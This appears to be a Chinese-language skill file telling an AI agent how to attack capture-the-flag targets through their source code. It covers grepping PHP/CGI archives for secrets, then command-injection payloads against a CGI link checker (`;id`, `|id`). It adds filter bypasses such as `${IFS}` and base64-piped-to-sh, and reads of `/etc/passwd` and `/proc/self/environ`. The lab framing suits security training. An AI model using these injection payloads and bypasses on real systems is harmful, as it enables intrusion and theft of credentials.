---
name: php-source-audit
when: 靶标给了一个 tar.gz / 源码包（PHP、CGI、脚本），要找 token 或后门入口
triggers: php, tar.gz, 源码, SPINNER_TOKEN, cgi, 审计, 代码
---

# 拿到源码包之后：先找「谁能读 token」，不要先跑扫器

## 适用
- 入口（`/download/`）直接给了 `tar.gz`、`zip`、`.php` 源码。
- 题目文案提到「读完代码就知道 token 在哪」。

## 步骤
1. **下载并解包**（不要用浏览器式的大请求，用 http.py 存到文件）：
   ```
   python3 /workspace/agent/tools/webreq.py GET http://<t>/download/portal.tar.gz --save /tmp/portal.tar.gz
   mkdir -p /tmp/src && tar xzf /tmp/portal.tar.gz -C /tmp/src && find /tmp/src -type f | head -50
   ```
2. **按敏感度排序读文件**（不用全读）：
   - `*.cgi`、`*.pl`、`bin/`、`ops/`、`cron/` —— 这些通常以高权限跑，且不爱做校验；
   - `config*`、`*.env`、`*.ini`、`docker-compose*` —— token 常量、密钥、内部地址；
   - `includes/`、`lib/` 里的 `auth`、`session`、`token` 关键字。
   ```
   grep -rn --include='*.php' --include='*.cgi' --include='*.pl' -iE 'token|secret|passwd|exec|system|include\\(' /tmp/src | head -40
   ```
3. **找「命令注入 / 参数未过滤」的 CGI**：`ops/link-check.cgi` 这类工具通常直接
   `system("curl $url")` 或 `open(FH, "$path")`，对着 `$ENV{QUERY_STRING}` 不做过滤。
4. **构造请求**：CGI 在 `/cgi-bin/` 下跑，试：
   ```
   curl 'http://<t>/cgi-bin/ops/link-check.cgi?url=http://127.0.0.1:80/;id'
   curl 'http://<t>/ops/link-check.cgi?url=|id'
   ```
   还要试 POST + `Content-Type: application/x-www-form-urlencoded`（有些 CGI 只读 stdin）。
5. **读 token**：注入成功后 `cat` 目标文件里的 `SPINNER_TOKEN` 定义，或直接
   `grep -r SPINNER_TOKEN /tmp/src` 找到它**被读取的路径**，再决定用哪个接口拿值。
6. **用 token 换 flag**：token 通常用于 `/spin`、`/api/prize` 之类接口的鉴权头，
   拿着它请求一次，flag 在响应里。

## 判据
- 成功：命令输出出现在响应里（`uid=33(www-data)`），或 token 值被读出。
- 半成功：报错信息暴露绝对路径/函数名（`Undefined index`、`system(): Argument`）→ 继续调参数。
- 失败：所有注入点都返回空 → 回头读 `.htaccess`/`nginx.conf` 看哪些目录**不经过 WAF**。

## 失败分支
- CGI 404：试 `cgi-bin/`、`scripts/`、`cgi/`，以及去掉 `.cgi` 后缀。
- 命令被过滤：用 `${IFS}` 替空格、`$()` 替反引号、base64 回连（`echo ... | base64 -d | sh`）。
- 完全没有命令执行：找文件读取（`?file=`、`?page=`、`?template=`），读
  `/proc/self/environ`、`/etc/passwd`，再回到 token 所在的配置文件。
